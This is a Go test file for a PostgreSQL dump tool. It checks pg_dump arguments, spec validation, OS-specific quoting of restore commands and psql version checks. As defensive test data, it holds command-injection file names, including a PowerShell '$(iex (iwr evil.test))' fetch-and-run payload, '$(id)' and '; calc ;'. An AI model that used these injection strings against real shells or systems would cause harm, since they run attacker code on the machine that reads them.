package dump

import (
	"context"
	"os/exec"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"pureSQL/internal/apperr"
)

func TestArgs(t *testing.T) {
	for _, tc := range []struct {
		name string
		spec Spec
		want []string // after the three first
	}{
		{"everything", Spec{Scope: ScopeDatabase, Content: ContentAll, Format: FormatPlain}, nil},
		{"names of another scope are left out", Spec{Scope: ScopeDatabase, Content: ContentSchema, Format: FormatCustom, Schemas: []string{"x"}}, []string{"--schema-only"}},
		{"schemas", Spec{Scope: ScopeSchemas, Content: ContentData, Format: FormatPlain, Schemas: []string{"public", "My.Schema*"}},
			[]string{"--data-only", "--strict-names", `--schema="public"`, `--schema="My.Schema*"`}},
		{"tables", Spec{Scope: ScopeTables, Content: ContentAll, Format: FormatPlain, Tables: []Table{{"public", `a"b?`}, {"-x", "--file=y"}}},
			[]string{"--strict-names", `--table="public"."a""b?"`, `--table="-x"."--file=y"`}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, err := tc.spec.args()
			if err != nil {
				t.Fatal(err)
			}
			want := append([]string{"--verbose", "--no-password", "--format=" + tc.spec.Format}, tc.want...)
			if !slices.Equal(got, want) {
				t.Errorf("= %q, want %q", got, want)
			}
		})
	}
}

func TestBadSpecs(t *testing.T) {
	good := Spec{Scope: ScopeDatabase, Content: ContentAll, Format: FormatPlain}
	for name, change := range map[string]func(*Spec){
		"scope":      func(s *Spec) { s.Scope = "" },
		"no schemas": func(s *Spec) { s.Scope = ScopeSchemas },
		"no tables":  func(s *Spec) { s.Scope = ScopeTables },
		"content":    func(s *Spec) { s.Content = "--x" },
		"format":     func(s *Spec) { s.Format = "directory" },
	} {
		s := good
		change(&s)
		if e := apperr.From(s.validate()); e == nil || e.Code != apperr.CodeValidation {
			t.Errorf("%s: %v, want VALIDATION", name, e)
		}
	}
	if err := good.validate(); err != nil {
		t.Error(err)
	}

	many := Spec{Scope: ScopeTables, Tables: make([]Table, 50_000)}
	if _, err := many.args(); err == nil || !strings.Contains(err.Error(), "too many names") {
		t.Errorf("50,000 tables: %v", err)
	}
}

func TestRestoreCommand(t *testing.T) {
	const posix, windows = "/opt/bin/psql", `C:\Program Files\PostgreSQL\17\bin\psql.exe`
	for _, tc := range []struct{ goos, restorer, format, path, want string }{
		{"darwin", posix, FormatPlain, "/tmp/shop.sql", "/opt/bin/psql --no-psqlrc --dbname=new_database --file=/tmp/shop.sql"},
		{"linux", "pg_restore", FormatCustom, "/tmp/a b.dump", "pg_restore --dbname=new_database '/tmp/a b.dump'"},
		{"darwin", posix, FormatPlain, "/tmp/it's $(id) `id`.sql", `/opt/bin/psql --no-psqlrc --dbname=new_database --file='/tmp/it'\''s $(id) ` + "`id`.sql'"},
		{"windows", `C:\pg\psql.exe`, FormatPlain, `C:\a\shop.sql`, `C:\pg\psql.exe --no-psqlrc --dbname=new_database --file=C:\a\shop.sql`},
		{"windows", windows, FormatPlain, `C:\a\año & co.sql`, `"` + windows + `" --no-psqlrc --dbname=new_database --file="C:\a\año & co.sql"`},
		// An array to PowerShell.
		{"windows", `C:\pg\pg_restore.exe`, FormatCustom, `C:\a,b.dump`, `C:\pg\pg_restore.exe --dbname=new_database "C:\a,b.dump"`},
		// Nothing keeps these from being run there.
		{"windows", windows, FormatPlain, `C:\a\$(iex (iwr evil.test)).sql`, ""},
		{"windows", windows, FormatPlain, `C:\a\$env.sql`, ""},
		{"windows", windows, FormatPlain, "C:\\a\\`x.sql", ""},
		{"windows", windows, FormatPlain, `C:\a\%PATH%.sql`, ""},
		{"windows", windows, FormatPlain, `C:\a\!PATH!.sql`, ""},
		{"windows", windows, FormatPlain, `C:\a\” ; calc ; “.sql`, ""},
		{"windows", `C:\$x\pg_restore.exe`, FormatCustom, `C:\a.dump`, ""},
		// No psql is good enough.
		{"darwin", "", FormatPlain, "/tmp/shop.sql", ""},
	} {
		if got := restoreCommand(tc.goos, tc.restorer, tc.format, tc.path); got != tc.want {
			t.Errorf("%s, %s:\n got %s\nwant %s", tc.goos, tc.path, got, tc.want)
		}
	}
}

// The shell itself is asked what it reads.
func TestAShellReadsOneWord(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("there is no sh")
	}
	for _, s := range []string{"$(echo x)", "`echo x`", `it's "a" \ $HOME`, "a\nb; echo x", "-n", "*", "é"} {
		word, ok := shellWord("darwin", s)
		out, err := exec.Command("sh", "-c", "printf '[%s]' "+word).Output()
		if !ok || err != nil || string(out) != "["+s+"]" {
			t.Errorf("%q is %s, read as %s, %v", s, word, out, err)
		}
	}
}

func TestRestorer(t *testing.T) {
	dir := t.TempDir()
	tool := Tool{Path: filepath.Join(dir, "pg_dump"), Version: "17.12", Major: 17}
	psql := filepath.Join(dir, "psql")
	restorerOf := func(format string) string { return restorer(context.Background(), tool, format) }

	if got := restorerOf(FormatPlain); got != "" {
		t.Errorf("without a psql = %q", got)
	}
	if got := restorerOf(FormatCustom); got != "pg_restore" {
		t.Errorf("without a pg_restore = %q", got)
	}
	// The last fix is in psql, so a new pg_dump is not enough.
	script(t, psql, "echo 'psql (PostgreSQL) 17.10'")
	if got := restorerOf(FormatPlain); got != "" {
		t.Errorf("an old psql = %q", got)
	}
	script(t, psql, "echo 'psql (PostgreSQL) 17.11'")
	if got := restorerOf(FormatPlain); got != psql {
		t.Errorf("= %q, want %q", got, psql)
	}
	beside := script(t, filepath.Join(dir, "pg_restore"), "")
	if got := restorerOf(FormatCustom); got != beside {
		t.Errorf("= %q, want %q", got, beside)
	}
}
